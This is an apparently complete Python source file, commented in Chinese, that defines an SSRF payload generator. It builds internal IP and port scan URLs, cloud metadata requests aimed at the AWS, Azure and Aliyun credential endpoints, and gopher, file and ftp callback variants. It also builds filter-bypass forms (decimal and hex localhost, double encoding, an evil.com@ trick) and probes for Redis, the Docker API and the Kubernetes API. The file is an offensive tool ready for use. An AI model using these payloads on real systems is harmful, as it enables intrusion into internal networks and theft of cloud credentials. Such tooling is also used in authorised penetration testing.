"""
SSRF Payload Generator
生成SSRF (Server-Side Request Forgery) payload
"""

from typing import List


class SSRFPayloadGenerator:
    """SSRF Payload生成器"""
    
    def generate_internal_scan(self, ip_range: str = '192.168.1') -> List[str]:
        """
        生成内网扫描payload
        
        Args:
            ip_range: IP段 (如 192.168.1)
        
        Returns:
            Payload列表
        """
        payloads = []
        
        # 常见内网IP
        for i in range(1, 255):
            payloads.append(f"http://{ip_range}.{i}")
        
        # 常见端口
        common_ports = [80, 443, 8080, 8443, 3306, 6379, 27017, 9200]
        for port in common_ports:
            payloads.append(f"http://127.0.0.1:{port}")
            payloads.append(f"http://localhost:{port}")
        
        return payloads
    
    def generate_cloud_metadata(self, cloud_provider: str = 'aws') -> List[str]:
        """
        生成云元数据访问payload
        
        Args:
            cloud_provider: 云服务商 (aws, gcp, azure, aliyun)
        
        Returns:
            Payload列表
        """
        payloads = []
        
        if cloud_provider == 'aws':
            # AWS元数据
            payloads.append('http://169.254.169.254/latest/meta-data/')
            payloads.append('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
            payloads.append('http://169.254.169.254/latest/user-data/')
            payloads.append('http://169.254.169.254/latest/dynamic/instance-identity/document')
        
        elif cloud_provider == 'gcp':
            # GCP元数据
            payloads.append('http://metadata.google.internal/computeMetadata/v1/')
            payloads.append('http://metadata.google.internal/computeMetadata/v1/instance/')
            payloads.append('http://metadata.google.internal/computeMetadata/v1/project/')
        
        elif cloud_provider == 'azure':
            # Azure元数据
            payloads.append('http://169.254.169.254/metadata/instance?api-version=2021-02-01')
            payloads.append('http://169.254.169.254/metadata/identity/oauth2/token')
        
        elif cloud_provider == 'aliyun':
            # 阿里云元数据
            payloads.append('http://100.100.100.200/latest/meta-data/')
            payloads.append('http://100.100.100.200/latest/meta-data/instance-id')
            payloads.append('http://100.100.100.200/latest/meta-data/ram/security-credentials/')
        
        return payloads
    
    def generate_callback(self, callback_url: str) -> List[str]:
        """
        生成回调payload
        
        Args:
            callback_url: 回调URL
        
        Returns:
            Payload列表
        """
        payloads = []
        
        # HTTP回调
        payloads.append(callback_url)
        payloads.append(f"{callback_url}?ssrf=test")
        
        # 各种协议
        payloads.append(callback_url.replace('http://', 'https://'))
        payloads.append(callback_url.replace('http://', 'ftp://'))
        payloads.append(callback_url.replace('http://', 'file://'))
        payloads.append(callback_url.replace('http://', 'gopher://'))
        
        return payloads
    
    def generate_bypass_payloads(self, target_url: str) -> List[str]:
        """
        生成绕过payload
        
        Args:
            target_url: 目标URL
        
        Returns:
            Payload列表
        """
        payloads = []
        
        # 原始URL
        payloads.append(target_url)
        
        # IP变形
        if '127.0.0.1' in target_url:
            payloads.append(target_url.replace('127.0.0.1', 'localhost'))
            payloads.append(target_url.replace('127.0.0.1', '127.1'))
            payloads.append(target_url.replace('127.0.0.1', '0.0.0.0'))
            payloads.append(target_url.replace('127.0.0.1', '0'))
            payloads.append(target_url.replace('127.0.0.1', '2130706433'))  # 十进制
            payloads.append(target_url.replace('127.0.0.1', '0x7f000001'))  # 十六进制
        
        # URL编码
        payloads.append(target_url.replace('/', '%2f'))
        payloads.append(target_url.replace(':', '%3a'))
        
        # 双重编码
        payloads.append(target_url.replace('/', '%252f'))
        
        # @绕过
        payloads.append(f"http://evil.com@{target_url.replace('http://', '')}")
        
        return payloads
    
    def generate_common_services(self) -> List[str]:
        """
        生成常见内网服务payload
        
        Returns:
            Payload列表
        """
        services = [
            # Redis
            'http://127.0.0.1:6379',
            'gopher://127.0.0.1:6379/_INFO',
            
            # MySQL
            'http://127.0.0.1:3306',
            
            # MongoDB
            'http://127.0.0.1:27017',
            
            # Elasticsearch
            'http://127.0.0.1:9200',
            'http://127.0.0.1:9200/_cat/indices',
            
            # Spring Boot Actuator
            'http://127.0.0.1:8080/actuator',
            'http://127.0.0.1:8080/actuator/env',
            'http://127.0.0.1:8080/actuator/health',
            
            # Docker API
            'http://127.0.0.1:2375/containers/json',
            
            # Kubernetes API
            'http://127.0.0.1:8001/api/v1/namespaces',
        ]
        
        return services


# 测试代码
if __name__ == '__main__':
    generator = SSRFPayloadGenerator()
    
    print("=== Cloud Metadata (AWS) ===")
    aws_payloads = generator.generate_cloud_metadata('aws')
    for payload in aws_payloads:
        print(payload)
    
    print("\n=== Common Services ===")
    services = generator.generate_common_services()
    for service in services[:5]:
        print(service)
    
    print("\n=== Bypass Payloads ===")
    bypass_payloads = generator.generate_bypass_payloads('http://127.0.0.1:8080')
    for payload in bypass_payloads[:5]:
        print(payload)
    
    print("\n✅ SSRF Payload Generator测试完成！")
